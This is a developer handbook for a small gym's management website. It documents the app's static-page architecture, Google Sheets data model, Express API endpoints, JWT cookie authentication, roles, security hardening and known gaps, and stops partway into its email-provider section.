# Fitness Club Tarsadi — Complete Project Handbook (Single Source of Truth)

> **Purpose of this file:** everything an engineer (human or AI) needs to understand, run, deploy and extend this codebase. Paste this one file into any AI assistant and it will have the full context: business domain, architecture, data model, API, security model, features, configuration, deployment, known defects and the recommended next steps.
>
> **Project root:** `g:\Fitness Club Gym`
> **Document date:** December 2026
> **Applies to:** `main` branch, Vercel deployment `fitness-club-tarsadi`

---

## 0. How to use this document with an AI

When you hand this file to an AI, tell it:

> "This is the complete handbook of my Fitness Club Tarsadi project. Read it fully before answering. Do not invent features — if something is not described here, say so and ask."

Ground rules the AI must respect (they are all verified facts about this codebase):

1. There is **no bundler, no transpiler and no framework**. Plain HTML/CSS + ES5-style browser scripts loaded with `<script src>` tags. The single build step is `node scripts/build-static.js` — a zero-dependency script that copies an allow-list into `dist/`; it never transforms CSS or JS. Never propose npm/webpack/React migrations unless the user asks for a rewrite.
2. **Google Sheets (API v4) is the production database.** `data/db.json` is only a *local development fallback*. In `NODE_ENV=production` the backend **refuses to start** without Sheets credentials.
3. The browser keeps an **in-memory mirror** of the data (`window.GymDB`). Pages never read MySQL/Postgres/localStorage for business data.
4. Authentication is a **JWT inside an httpOnly cookie** named `gym_session` (2-hour lifetime, rolling refresh). There is no `express-session`, no server-side session store.
5. **Attendance tracking was removed** from this product line. Old documents/scripts may still mention it; do not treat attendance as an existing feature.
6. Public page set is exactly: `index`, `about`, `facilities`, `gallery`, `membership`, `contact`. There is **no** `trainers.html`.
7. Admin page set is exactly: `dashboard`, `members`, `member-profile`, `plans`, `fees`, `payments`, `receipts`, `reports`, `inquiries`, `settings`, `login`.
8. Email is the **only live notification channel**. SMS exists in code but is paused by `COMMUNICATION_TEST_MODE=email_only`.
9. Never put secrets (service-account keys, app passwords, JWT secret, admin password) into client code, HTML, docs or git.
10. The backend has **no scheduler/cron**. Reminders and status recalculations only happen when an admin clicks something or a record is written.

---

## 1. What this project is

**Fitness Club Tarsadi** (formerly *Fitness Club Tarsadi*) is a gym management platform + marketing website for a single gym in Gujarat, India.

- **Address:** Pgp Township, Kim - Kosamba Rd, Opp. Vaibhav Bungalows, Tarsadi, Kosamba, Gujarat 394120
- **Phone:** +91 99999 00000
- **Hours:** Monday–Saturday 6:00 AM – 9:30 PM, Sunday closed
- **Brand language:** "Fitness Club Tarsadi", tagline *Train Hard. Live Strong.*
- **Visual system:** deep charcoal `#0E100F`, off-white canvas `#F4F5F2`, electric lime accent `#C8F536` (dark/lime theme; CSS variables in `css/style.css` and `css/admin.css`)

The product has four surfaces:

| Surface | What it is | Where it lives |
| :--- | :--- | :--- |
| Public marketing site | 6 static pages, inquiry form, gallery lightbox, membership pricing | repo root `*.html` |
| Admin portal | 11 static pages for members, plans, payments, fees, receipts, reports, inquiries, settings | `admin/*.html` |
| REST API | Express app exposing `/api/*` (auth, members, payments, plans, inquiries, email, sms, system) | `server/` + `api/index.js` |
| Persistence | Google Sheets worksheets via a service account (one worksheet per entity) | `server/services/database/` |

Business flows implemented end-to-end: lead capture → inquiry pipeline → member conversion → plan assignment → fee tracking → partial/full payments → receipts (print + email) → renewal → reminders → reports → backup/restore.

---

## 2. Current state snapshot

| Area | Status |
| :--- | :--- |
| Hosting | Vercel: static pages on the CDN edge + one Node serverless function serving `/api/*` **and** `/admin/*` (`vercel.json`, `api/index.js`) |
| Repository | GitHub `Rajveersinh016/Fitness-Club-Tarsadi`, branch `main`; Vercel project `fitness-club-tarsadi` (linked via `.vercel/repo.json`) |
| Database | Google Sheets API v4, Google Cloud service account, worksheets created by `scripts/initialize-google-sheet.js` |
| Local DB fallback | `data/db.json` via `LocalFileService` (development only; in production the factory throws instead of falling back) |
| Auth | JWT HS256 in an httpOnly cookie (2 h lifetime, 10-minute rolling refresh), bcryptjs hashes, 3 roles; **durable** session revocation via an `AdminUsers.sessionVersion` column, **durable** login lockout via `lockedUntil`, role-change invalidation |
| Email | Active. Default provider Gmail SMTP (Nodemailer), alternative Resend (axios). Never invoked by any automated test |
| SMS | MSG91 provider implemented, **paused** by `COMMUNICATION_TEST_MODE=email_only` |
| Reminders | Manual, admin-triggered only. Automatic delivery is **not implemented**; an inert, token-guarded, idempotent endpoint is prepared and stays disabled (§13) |
| Attendance | Removed (sheets, routes, pages and APIs deleted) |
| WhatsApp | Removed |
| Build tooling | `npm run build` publishes an explicit allow-list to `dist/`; `npm run verify:dist` re-checks the output; no CSS/JS transformation. `npm start` runs Express unbuilt for local work |
| Tests | `npm test` — 54 assertions, isolated temp database, stubbed providers. `node scripts/run-browser-tests.js` — 143 browser checks (17 pages × 7 viewports + 24 workflows) against a synthetic database |
| CI | `.github/workflows/ci.yml` — install, syntax check, tests, build, dist allow-list verification, tracked-credential gate (`npm run verify:tracked`). No deployment, no production credentials. Runs on GitHub: run #6 on `a8d46b4` completed all 9 steps successfully in 22s, and the workflow `state` is `active`. It installs only the root manifest, because `server/package.json` declares no dependencies |
| Docs | This file is the authoritative handbook. Superseded reports are archived under `audit/archive/` |

Verification endpoints after any deployment:

```
GET /api/health              → { status, service, database, provider, timestamp }
GET /api/health/database     → auth required, full provider health/readiness object
GET /admin/login.html        → login page (HTTP 200)
```

---

## 3. Tech stack and dependency map

### 3.1 Layers

| Layer | Technology | Notes |
| :--- | :--- | :--- |
| Markup | HTML5, hand-written | Public + admin pages, no templating engine |
| Styling | CSS3 custom properties, media queries | `css/style.css`, `css/responsive.css`, `css/admin.css` (≈86 KB total) |
| Client JS | Vanilla ES5 IIFE modules exposing globals | `window.GymDB`, `window.EmailClient`, `window.ReminderEngine`, `window.showToast`, `window.openModal`, … |
| Charts | Hand-rolled SVG via DOM APIs | `drawBarChart`, `drawLineChart`, `drawDonutChart` in `js/main.js` |
| HTTP client | `fetch` with `credentials: 'include'`, `cache: 'no-store'` | `js/db.js`, `js/email-client.js` |
| Server | Node.js ≥ 18, Express 4 | `server/server.js` |
| Auth | `jsonwebtoken` (HS256), `bcryptjs` (10 rounds), `cookie-parser` | `server/middleware/auth.middleware.js` |
| Hardening | `helmet` (CSP + HSTS), `cors` allow-list, `express-rate-limit` | `server/server.js` |
| Database | `googleapis` → Sheets API v4 | `server/services/database/google-sheets.service.js` |
| Email | `nodemailer` (Gmail SMTP) / `axios` (Resend REST) | `server/services/email/*` |
| SMS | `axios` → MSG91 | `server/services/sms/*` |
| Tooling | `dotenv`, `nodemon` (dev), `puppeteer-core` (QA screenshot script) | root + `server/package.json` |
| Hosting | Vercel (static + serverless) | `vercel.json`, `api/index.js` |

### 3.2 Two `package.json` files (important)

| File | Used by | Key scripts | Declared dependencies |
| :--- | :--- | :--- | :--- |
| `package.json` (root) | Vercel build, local `npm start` | `start`, `dev`, `build`, `test`, `test:integration`, `init:sheets`, `migrate:schema`, `migrate:data`, `admin:create`, `admin:reset-password`, `db:reset`, `seed:test` | express, cors, helmet, cookie-parser, express-rate-limit, dotenv, googleapis, jsonwebtoken, bcryptjs, nodemailer, axios |
| `server/package.json` | pointer manifest that marks the package boundary and nothing else | **none** | **none** — installing from inside `server/` does nothing; run `npm install` at the root |

Consequence: only the root manifest may be installed from. `server/package.json` exists so the backend directory is still a package boundary; it declares nothing, so `npm install` inside `server/` is a no-op rather than a broken tree. See §19.1.

---

## 4. Repository map

```text
Fitness Club Gym/
├─ index.html, about.html, facilities.html, gallery.html,
│  membership.html, contact.html        Public marketing site (static)
├─ admin/                               Admin portal (static HTML, one page per module)
│  ├─ login.html                        Auth gateway
│  ├─ dashboard.html                    KPIs, charts, pending fees, expiring list, recent members
│  ├─ members.html                      Directory, search/filter/paginate, add/edit, pay, remind
│  ├─ member-profile.html               Profile + payment history + reminders + receipts
│  ├─ plans.html                        Membership plan CRUD (Memberships worksheet)
│  ├─ fees.html                         Outstanding dues ledger, bulk reminders, CSV export
│  ├─ payments.html                     Payment ledger, filters, receipt modal
│  ├─ receipts.html                     Printable receipt generator + email receipt
│  ├─ reports.html                      Revenue / membership analytics, CSV export
│  ├─ inquiries.html                    Lead pipeline, convert to member
│  └─ settings.html                     Gym info, DB health, reminder thresholds, backup/restore,
│                                       email config test, data export, change password, biometric placeholder
├─ js/                                  Browser modules (load order matters)
│  ├─ db.js                             GymDB: in-memory store + REST persistence (single data source)
│  ├─ data.js                           Adapters/formatters + auth helpers + GYM_CONFIG
│  ├─ main.js                           UI toolkit: toast, modal, counters, validation, charts, CSV, inquiry form
│  ├─ admin.js                          Admin shell: greeting, nav, guards, logout, global helpers
│  ├─ sidebar.js                        Sidebar rendering/active state/mobile drawer
│  ├─ navigation.js                     Public site nav + smooth scroll + scroll spy
│  ├─ members.js                        Members page controller (table, filters, modals)
│  ├─ plans.js                          Plans page controller (cards, CRUD modals)
│  ├─ email-client.js                   EmailClient → /api/email/*
│  └─ reminder-engine.js                Eligibility, dispatch, dedupe, retry, audit
├─ css/                                 style.css, responsive.css, admin.css
├─ assets/images/                       equipment, gallery, generated, gym, hero, members, trainers
├─ server/
│  ├─ server.js                         Express app, middleware chain, route mounts, static serving, guards
│  ├─ config/constants.js               WORKSHEETS, SHEET_HEADERS, ID_PREFIXES, ROLES, status enums
│  ├─ config/google-service-account.json Local service-account key (git-ignored, never commit)
│  ├─ middleware/auth.middleware.js     JWT create/verify/revoke, requireAuth, requireRole, cookie options
│  ├─ routes/                           9 mounted routers (auth, member, payment, inquiry, membership,
│  │                                    settings, system, email, sms)
│  ├─ controllers/                      Business logic for auth, member, payment, inquiry, membership, settings
│  ├─ services/database/index.js        Provider factory (Sheets primary, local fallback, prod hard-fail)
│  ├─ services/database/google-sheets.service.js  Sheets CRUD, header mapping, cache, retry, batchGetAll
│  ├─ services/database/local-file.service.js     JSON fallback with identical interface
│  ├─ services/email/                   provider factory, gmail-smtp, resend, 8 templates
│  ├─ services/sms/                     MSG91 provider + interface
│  ├─ utils/                            phone.js (E.164 normalization), write-queue.js (serialized writes)
│  ├─ scripts/                          reset-db.js, seed-test-users.js
│  └─ tests/test-suite.js               Custom API test runner
├─ api/index.js                         Vercel serverless entry (exports the Express app)
├─ scripts/                             CLI: initialize sheets, migrate, clean, create admin, reset password,
│                                       verify Sheets, verify live CRUD, security audits, env sync, browser QA
├─ data/                                db.json (local fallback), test-users fixtures
├─ vercel.json                          Rewrites (/api/*), redirects (/admin → login), security/cache headers
├─ .env / .env.example                  Configuration (git-ignored / template)
└─ README.md                            THIS FILE — single source of truth
```

**Removed in the December 2026 cleanup:** `backup_pre_migration/` (pre-Sheets snapshot), `scratch/` (one-off scripts), `data/*.migration_backup_*.json`, `data/attendance_backup.json`, `data/sessions.json`, `server/data/file-db.js` + `server/routes/data.routes.js` (dead legacy JSON-DB CRUD that was never mounted), `server/scripts/seed.js`, and `docs/` (folded into this file).

---

## 5. Architecture and request lifecycle

### 5.1 High-level

```text
Browser (static HTML + js/*)
   │  fetch('/api/...', credentials: 'include')
   ▼
Vercel rewrite: /api/(.*) → /api/index.js  →  Express app (server/server.js)
   │
   ├─ helmet (CSP/HSTS) → cors (allow-list) → cookie-parser → json(urlencoded)
   ├─ authenticate()          decode gym_session JWT, attach req.user, rolling refresh
   ├─ rate limiter (/api 300/min) → no-store cache headers
   ├─ routers: /api/auth /api/members /api/payments /api/inquiries
   │           /api/memberships /api/settings /api/email /api/sms /api (system)
   │           + GET /api/sync/all (auth, 60/min)
   ├─ static file guard (blocks /server, /data, /scripts, dotfiles, *.md, *.json, …)
   ├─ /admin guard (server-rendered deployments) + express.static(repo root)
   └─ 404 JSON for unknown /api, global error handler (masked messages)
   │
   ▼
Controller → getDatabaseService() → GoogleSheetsService (or LocalFileService in dev)
   │                                  └─ Read cache (TTL 60s local / 2s on Vercel), retry/backoff,
   │                                     WriteQueue (serialized writes), header-driven row mapping
   ▼
Google Sheets API v4 (service-account auth) → 8 worksheets
```

### 5.2 Client data lifecycle

1. Page loads `js/db.js` → `GymDB` object with an empty in-memory `_store` and hard-coded default plans/settings.
2. Any page controller awaits `GymDB.ready` (or `GymDB.init()`), which calls `GET /api/sync/all`.
   - 401 (not logged in) → silently keeps defaults; inside `/admin/` it redirects to `login.html`.
3. On success the store is hydrated; `document` dispatches `gymdb:ready`.
4. Page controllers subscribe to `gymdb:ready` and (re)render tables/cards.
5. Mutations go through `GymDB.<repo>.<action>()` → REST call → the in-memory store is patched **after** the response. There are no optimistic local writes: if the API rejects the change, `apiRequest` throws and the UI must surface the failure (§41).
6. After payments/renewals the API returns the updated **member** too, so the store's balance stays in sync.

### 5.3 Server middleware order (exact, from `server/server.js`)

1. `dotenv` (root `.env`, then `server/.env`)
2. `trust proxy = 1`, `x-powered-by` disabled, HTTPS redirect in production
3. `helmet` (CSP, HSTS 1y, frameguard, referrer policy)
4. `cors` — allows: no-Origin requests, same-host origin, `ALLOWED_ORIGINS` list, `VERCEL_URL`/`VERCEL_PROJECT_PRODUCTION_URL`
5. `cookie-parser`, `express.json({limit:'2mb'})`, `express.urlencoded`
6. `authenticate` (global; never blocks, only populates `req.user`)
7. `express-rate-limit` 300 req/min on `/api`
8. `/api` `Cache-Control: no-store` (+ Pragma/Expires)
9. Route mounts (auth, members, payments, inquiries, memberships, settings, email, sms, system)
10. `GET /api/sync/all` (requireAuth + 60/min limiter)
11. `GET /favicon.ico` → 204
12. Static/secret path blocklist
13. `/admin` no-store headers + `/admin` session guard + redirect `/admin` → dashboard or login
14. `express.static(root, { dotfiles: 'deny' })`
15. `/api` 404 JSON, global error handler

---

## 6. Data model (Google Sheets)

Eight worksheets; headers are the schema (`server/config/constants.js`). Every row is mapped by column position, so **adding a field requires adding it to `SHEET_HEADERS` first** and then extending the sheet's header row.

| Worksheet | Purpose | Columns |
| :--- | :--- | :--- |
| `Members` | Member master record | `id, memberId, name, phone, email, gender, age, bloodGroup, address, emergencyContact, planId, membership, joinDate, expiryDate, feeAmount, paidAmount, pendingAmount, feeStatus, feeDueDate, status, notes, createdAt, updatedAt` |
| `Memberships` | Plan catalogue | `id, name, durationMonths, price, feeAmount, features, createdAt, updatedAt` |
| `Payments` | Receipt/transaction ledger | `id, memberId, memberName, amount, date, method, reference, plan, status, dueDate, notes, createdAt, updatedAt` |
| `Inquiries` | Website leads + pipeline | `id, name, phone, email, plan, message, date, status, convertedMemberId, notes, createdAt, updatedAt` |
| `Reminders` | Per-member reminder audit + dedupe ledger | `id, memberId, reminderType, channel, targetDate, campaignId, status, sentAt` |
| `Messages` | Outbound message log | `id, recipient, subject, template, channel, status, provider, providerId, errorDetails, sentAt` |
| `Settings` | Key/value store (JSON strings auto-parsed) | `key, value, updatedAt` |
| `AdminUsers` | Admin accounts | `id, username, passwordHash, role, fullName, email, status, lastLogin, createdAt, updatedAt` |

### 6.1 ID conventions

| Prefix | Entity | Example |
| :--- | :--- | :--- |
| `GYM` | Member | `GYM-000001` |
| `RCP` | Payment receipt | `RCP-000001` |
| `PLN` | Membership plan | `PLN-000001` |
| `INQ` | Inquiry | `INQ-000001` |
| `REM` | Reminder log | `REM-000001` |
| `MSG` | Message log | `MSG-000001` |
| `USR` | Admin user | `USR-000001` |

IDs are generated monotonically by scanning existing rows for the highest numeric suffix (`generateUniqueId`), so they never collide after deletes.

### 6.2 Enumerations

- **Member status:** `Active`, `Expired`, `Irregular`
- **Fee status:** `Paid`, `Partial`, `Pending`, `Overdue`
- **Inquiry status:** `New`, `Contacted`, `Converted`, `Closed`
- **Roles:** `Super Admin`, `Manager`, `Staff` (`requireRole` treats `admin` as Super Admin)
- **Payment methods:** `Cash`, `UPI`, `Card`, `Bank Transfer`, `Cheque`

### 6.3 Business rules encoded in the backend

**Member creation (`POST /api/members`)**
- Name 2–100 chars; phone matches `^[0-9+ -]{7,15}$`; optional email validated.
- Plan is resolved from `Memberships` by `planId` **or** fuzzy plan-name match; the plan's `durationMonths` and `price` win over client-supplied values.
- `expiryDate` = join date + plan duration (fallbacks: annual +1y, half +6m, quarterly +3m, else +1m).
- `paidAmount=0`, `pendingAmount=feeAmount`, `feeStatus=Pending`, `status=Active`.
- A **WELCOME** email is dispatched asynchronously (`setImmediate`) when the member has an email; failures never block the response.

**Payment (`POST /api/payments`)**
- Amount must be 1…5,00,000; method whitelisted.
- **Duplicate guards:** same `reference` anywhere → 409; same member + same amount within 30 s → 409.
- **Overpayment:** if amount > pending and pending > 0 → 400 unless `allowCredit: true`; the excess is stored as `advanceCredit`.
- Recomputes `paidAmount`, `pendingAmount = max(0, feeAmount - paidAmount)`, `feeStatus` (Paid / Partial / Pending).
- Creates a `Payments` receipt and, when the member has an email, asynchronously emails the receipt (`RECEIPT_EMAIL` alias `PAYMENT_RECEIPT`).

**Payment update/delete** re-reconciles the member from the full payment list (sum of `status === 'Paid'` rows).

**Renewal (`POST /api/members/:id/renew`)**
- Extends from `expiryDate` when still valid, otherwise from today, by `durationMonths`.
- Accumulates `feeAmount` and `paidAmount`; recomputes pending/status; sets member back to `Active`.
- When `paidAmount > 0` a new `RCP` payment row is created with note `Renewal for N month(s) until YYYY-MM-DD`.

**Member delete** cascades to that member's payments.

**Inquiry convert** creates a member from the lead, marks the inquiry `Converted`, stores `convertedMemberId`, and is idempotent (rejects double conversion).

**Settings** are stored one row per key; values that look like JSON are serialized on write and parsed on read. Known keys: `gymInfo`, `reminderRules`, plus whatever the settings page writes.

### 6.4 Sheets-specific constraints

- Reads are `A2:Z10000` — **hard cap of ~9,999 data rows per worksheet**.
- Google Sheets quota ≈ 60 read requests/min/service-account; the service uses an in-memory read cache (default 60 s locally, 2 s on Vercel, override with `SHEETS_CACHE_TTL_MS`) and a `batchGetAll` call for `/api/sync/all`.
- Dates are stored as `'YYYY-MM-DD` text literals to stop Sheets auto-converting them to serial numbers; values starting with `+`/`=` are prefixed with `'` to block formula injection.
- Writes are serialized through `WriteQueue` to avoid interleaved appends; single-instance only.

---

## 7. API reference

Base URL: same origin, path prefix `/api`. All JSON. Session cookie `gym_session` (or `Authorization: Bearer <token>`).

### 7.1 Authentication

| Method | Endpoint | Auth | Rate limit | Behaviour |
| :--- | :--- | :--- | :--- | :--- |
| POST | `/api/auth/login` | public | 15 / 5 min / IP + 5 failed attempts per username → 15 min lock | bcrypt compare, sets httpOnly cookie, returns `{token, user}` |
| POST | `/api/auth/logout` | public | — | revokes JTI in memory, clears cookie |
| GET | `/api/auth/me` | public | — | `{authenticated:false}` when logged out (200, never 401) |
| POST | `/api/auth/change-password` | user | — | verifies current password, enforces 10+ chars with upper/lower/digit/symbol, rejects a disallowed list |

Login error codes: `VALIDATION_ERROR`, `INPUT_TOO_LONG`, `INVALID_CREDENTIALS` (+remaining attempts), `ACCOUNT_LOCKED` (423), `ACCOUNT_DEACTIVATED` (403).

### 7.2 Members

| Method | Endpoint | Auth | Notes |
| :--- | :--- | :--- | :--- |
| GET | `/api/members` | user | filters `?status=&feeStatus=&search=` |
| GET | `/api/members/:id` | user | returns `{member, payments}` |
| POST | `/api/members` | user | creates + welcome email |
| POST | `/api/members/:id/renew` | user | extends plan, optional payment row |
| PUT | `/api/members/:id` | user | partial update, recalculates balance when `feeAmount` changes |
| DELETE | `/api/members/:id` | **Super Admin** | cascades payment deletion |

### 7.3 Payments

| Method | Endpoint | Auth | Notes |
| :--- | :--- | :--- | :--- |
| GET | `/api/payments` | user | filters `?memberId=&method=&status=`, newest first |
| GET | `/api/payments/:id` | user | single receipt |
| POST | `/api/payments` | user | duplicate/overpayment guards, receipt email |
| PUT | `/api/payments/:id` | Super Admin / Manager | re-reconciles member |
| DELETE | `/api/payments/:id` | **Super Admin** | voids receipt, re-reconciles |

### 7.4 Membership plans

| Method | Endpoint | Auth |
| :--- | :--- | :--- |
| GET | `/api/memberships` | **public** (pricing display) |
| POST | `/api/memberships` | Super Admin / Manager |
| PUT | `/api/memberships/:id` | Super Admin / Manager |
| DELETE | `/api/memberships/:id` | Super Admin |

### 7.5 Inquiries

| Method | Endpoint | Auth | Notes |
| :--- | :--- | :--- | :--- |
| POST | `/api/inquiries` | **public** | anti-spam 10 / 15 min / IP |
| GET | `/api/inquiries` | user | pipeline list |
| PUT | `/api/inquiries/:id` | user | status/notes updates |
| POST | `/api/inquiries/:id/convert` | user | creates member, marks converted |
| DELETE | `/api/inquiries/:id` | Super Admin / Manager | |

### 7.6 Settings

| Method | Endpoint | Auth |
| :--- | :--- | :--- |
| GET | `/api/settings` | user |
| PUT | `/api/settings` | Super Admin / Manager |

### 7.7 Email

| Method | Endpoint | Auth | Payload |
| :--- | :--- | :--- | :--- |
| GET | `/api/email/status` | user | — |
| POST | `/api/email/test` | user | `{to}` |
| POST | `/api/email/send` | user | `{to, subject?, html?, text?, template?, data?, memberId?, reminderType?}` |
| POST | `/api/email/bulk` | user | `{type, recipients:[{memberId,email,name,amount,membership}], campaignId?, scheduledDate?, customSubject?, customMessage?}` — per-recipient dedupe, logs `Messages` + `Reminders` |

### 7.8 SMS

| Method | Endpoint | Auth | Notes |
| :--- | :--- | :--- | :--- |
| GET | `/api/sms/status` | user | reports `paused` in email-only mode |
| POST | `/api/sms/send` | user | **returns `PAUSED / CHANNEL_PAUSED` when `COMMUNICATION_TEST_MODE=email_only`** |
| POST | `/api/sms/test` | user | same gate |

### 7.9 System

| Method | Endpoint | Auth | Notes |
| :--- | :--- | :--- | :--- |
| GET | `/api/health` | public | liveness + provider name/status |
| GET | `/api/health/database` | user | full health object (`provider: GOOGLE_SHEETS`, `isProductionReady`, …) |
| GET | `/api/backup` | Super Admin | 10 / 15 min; all 8 worksheets as download JSON |
| POST | `/api/restore` | Super Admin | 10 / 15 min; upsert-by-key, validates worksheet names |
| GET | `/api/sync/all` | user | 60/min; one round-trip hydrate for `GymDB` (members, memberships, payments, inquiries, messages, reminders, parsed settings) |

### 7.10 Response and error conventions

- Success: `{ success: true, ...payload }` (some GETs omit `success`, e.g. `/api/sync/all` and `/api/health`).
- Errors: `{ success: false, error: "human message", code?: "MACHINE_CODE" }` with 400/401/403/404/409/423/429/500/503.
- Unknown `/api/*` → 404 JSON. Unhandled exceptions → generic 500 (`SERVER_ERROR`), stack only in development.

---

## 8. Authentication, roles and security

### 8.1 Session model

- JWT signed HS256 with `SESSION_SECRET` (if absent/short, a deterministic key is derived from Google credentials + a hard-coded salt — warns in production).
- Payload: `jti, userId, username, role, fullName, email`, `exp` = 2 hours.
- Cookie: `gym_session`, `httpOnly`, `sameSite=lax`, `secure` when HTTPS/Vercel, `path=/`.
- Rolling refresh: requests older than 10 minutes re-issue the cookie.
- Logout adds the `jti` to an **in-memory** revocation map (pruned by expiry). On Vercel each serverless instance has its own map, so a revoked token can still work on a cold/other instance until expiry.

### 8.2 Roles

`requireAuth` → 401 when `req.user` is missing.
`requireRole(...)` → Super Admin always passes; comparison is case-insensitive; otherwise 403.
Effective permission matrix:

| Capability | Staff | Manager | Super Admin |
| :--- | :---: | :---: | :---: |
| Read everything, create/update members, record payments, send email | ✔ | ✔ | ✔ |
| Update/delete payments, edit plans, edit settings, delete inquiries | ✖ | ✔ | ✔ |
| Delete members, delete plans, backup, restore | ✖ | ✖ | ✔ |

### 8.3 Hardening inventory

- **Helmet**: CSP (`default-src 'self'`, `connect-src 'self'`, `frame-ancestors` via frameguard `sameorigin`, `object-src 'none'`, inline scripts/styles allowed), HSTS 1 year + preload, referrer policy, CORP same-origin.
- **CORS**: same-host always allowed (covers every Vercel preview domain), plus `ALLOWED_ORIGINS`; credentials enabled; unknown origins get `origin: false`.
- **Rate limits**: `/api` 300/min, login 15/5 min + per-username lockout, `/api/sync/all` 60/min, backup/restore 10/15 min, public inquiry 10/15 min.
- **No-store** on all `/api` responses (prevents 304/stale empty renders) and on `/admin` HTML.
- **Path blocklist** (404): dotfiles, `/server`, `/data`, `/scripts`, `/node_modules`, `/scratch`, `*.json`, `*.env`, `*.lock`, `*.md`, `*.log`, `*.yml`, `*.yaml`, `*.config.js`.
- **Static serving**: `dotfiles: 'deny'`, repo root only.
- **Input validation**: per-controller field checks, 2 MB body limit, bcrypt hashing, masked server errors, timing-attack dummy hash on login, formula-injection escaping for Sheets.
- **secrets**: only in `.env` / `server/config/google-service-account.json` (both git-ignored). No secret is ever returned by an API response.

### 8.4 Known security gaps (see §19 for the full list)

1. **Admin HTML is not protected on Vercel.** The `/admin` guard lives in Express, which never runs for static `.html` files on Vercel. Anyone can `GET /admin/settings.html` and see the markup; every API call inside it still returns 401. Mitigation today is client-side (401 → redirect). Fix = Vercel middleware or route admin through a function.
2. **CSRF**: no token; relies on `SameSite=Lax` + JSON-only bodies + CORS. Adequate but not defence-in-depth.
3. **Login lockout and JWT revocation are per-instance in memory** (serverless-safe only by expiry).

---

## 9. Frontend architecture

### 9.1 Module roles

| File | Global | Responsibility |
| :--- | :--- | :--- |
| `js/db.js` | `GymDB` | In-memory store + API persistence. `GymDB.ready`/`init()`/`sync()`, repositories `members`, `memberships`, `payments`, `inquiries`, `reminders`, `settings`. Emits `gymdb:ready`. Redirects `/admin/*` pages to `login.html` on 401. |
| `js/data.js` | `GYM_CONFIG`, helpers | Static business config (plans, facilities, hours), formatters (`formatDate`, `formatCurrency`, `getDaysUntilExpiry`, `escapeHtml`), read-only selectors (`getMembers`, `getPayments`, `getDashboardStats`, `getRevenueData`, `getExpiringMembers`, `getPendingFees`), auth helpers (`getCurrentUser`, `isAuthenticated`, `checkAuthSession`, `logout` via `/api/auth/me` + `/api/auth/logout`, user cached in `sessionStorage`). |
| `js/main.js` | UI kit | toasts, modal open/close with focus trap, scroll animations (`IntersectionObserver`), counters, button loading states, field/form validation, `createPaginator`, CSV export, SVG chart renderers, Indian number formatting, public inquiry submission to `/api/inquiries`, smooth scrolling + scroll spy. |
| `js/admin.js` | Admin shell | greeting, auth guard, sidebar user block, logout, page-level helpers. |
| `js/sidebar.js` | — | Sidebar markup/active state, mobile drawer, DB status pill. |
| `js/navigation.js` | — | Public nav toggling, scroll spy, back-to-top. |
| `js/members.js` | — | Members table: search, filters, pagination, add/edit modals, pay modal, reminder modal, row actions. |
| `js/plans.js` | — | Plan cards + create/edit/delete modals against `GymDB.memberships`. |
| `js/email-client.js` | `EmailClient` | `getStatus`, `sendTest`, `send`, `sendBulk` → `/api/email/*`. |
| `js/reminder-engine.js` | `ReminderEngine` | `calculateEligibleFeeReminders`, `sendEmail`, `sendBulkToSelected`, `retryFailedCampaign`, stubbed `sendSMS`/WhatsApp. Dedupe key = member + type + date + channel. |

### 9.2 Script load order (must be preserved)

Public pages: `db.js` → `data.js` → `main.js` → (`navigation.js` on all except index).
Admin pages: `db.js` → `data.js` → `main.js` → (`sidebar.js` on dashboard/settings) → `admin.js` → page controllers (`members.js`, `plans.js`) → (`email-client.js` → `reminder-engine.js` where messaging is used).

### 9.3 Page-level guards

- Every admin page except login contains an inline guard that replaces the document when opened via `file://` ("Direct file:// protocol access is blocked for security").
- `GymDB` redirects to `login.html` on any 401 while inside `/admin/`.
- Admin HTML is served with `no-store` (Express) so the browser back-button cannot show a stale session.

---

## 10. Feature inventory

### 10.1 Public website (6 pages)

| Page | Contents | Behaviour |
| :--- | :--- | :--- |
| `index.html` | Hero, animated stat counters, training zones, membership preview, gallery strip, inquiry form, location card | Counters/modal/toast via `main.js`; form → `POST /api/inquiries` |
| `about.html` | Studio story, mission, philosophy, facility highlights | Static + reveal animations |
| `facilities.html` | Equipment zones (cardio, free weights, resistance machines, functional) | Static cards |
| `gallery.html` | Photo grid | Click/keyboard lightbox |
| `membership.html` | Plan tiers, pricing, features, enquiry CTA | Reads live plans via `GymDB.memberships` (API is public) with static fallback |
| `contact.html` | Map iframe, phone/address/hours, inquiry form | `POST /api/inquiries` |

Public forms validate on the client, submit JSON, and show a toast; the backend enforces the 10-per-15-minutes anti-spam limit.

### 10.2 Admin portal (11 pages)

| Page | Purpose | Key behaviour |
| :--- | :--- | :--- |
| `login.html` | Sign-in | `POST /api/auth/login`, cookie session, redirects to dashboard |
| `dashboard.html` | Operational overview | KPIs from `getDashboardStats()` (total, active, expired, pending amount, total collected, expiring in 7 days), revenue trend, pending fees, expiring memberships, recent members, plan overview, quick actions |
| `members.html` | Member directory | Search, status/fee/plan filters, pagination, add/edit modals, record payment, email reminder, open profile |
| `member-profile.html` | Single member 360° | Personal data, plan/expiry, fee ledger, payment history, reminder + receipt actions |
| `plans.html` | Plan catalogue | Cards + create/edit/delete against `/api/memberships` ($/₹ price, duration, features) |
| `fees.html` | Outstanding dues | Pending/overdue list, totals, mark-paid, bulk email reminders, CSV export |
| `payments.html` | Transaction ledger | Filters (member, method, status), search, receipt modal, CSV export |
| `receipts.html` | Receipt generation | Printable receipt template (print dialog), email receipt via `EmailClient`/`ReminderEngine` |
| `reports.html` | Analytics | Revenue by month, membership distribution, collection summary, top members, CSV export |
| `inquiries.html` | Lead pipeline | Status workflow New → Contacted → Converted → Closed, convert-to-member, delete (manager+) |
| `settings.html` | System configuration | Gym information, **database health check** (`GET /api/health/database`), admin/security panel, reminder thresholds (`reminderRules`), data management (backup download `GET /api/backup`, restore `POST /api/restore`, CSV export), email configuration + test send, change password, biometric-integration placeholder |

### 10.3 Deliberately not implemented

Attendance/check-in, WhatsApp, member self-service portal, class/batch scheduling, trainer management, payroll, inventory, multi-branch, receipts PDF server-side (uses browser print), audit-log UI, scheduled/cron reminders, 2FA, user-management UI for `AdminUsers` (accounts are created/reset via CLI).

---

## 11. Email subsystem

### 11.1 Provider selection (`server/services/email/provider.factory.js`)

| `EMAIL_PROVIDER` | Provider class | Transport | Required env |
| :--- | :--- | :--- | :--- |
| `gmail` (default) | `gmail-smtp.provider.js` | Nodemailer SMTP | `GMAIL_SMTP_USER`, `GMAIL_SMTP_APP_PASSWORD`, optional `GMAIL_SMTP_HOST/PORT/SECURE`, `EMAIL_FROM_NAME`, `EMAIL_REPLY_TO` |
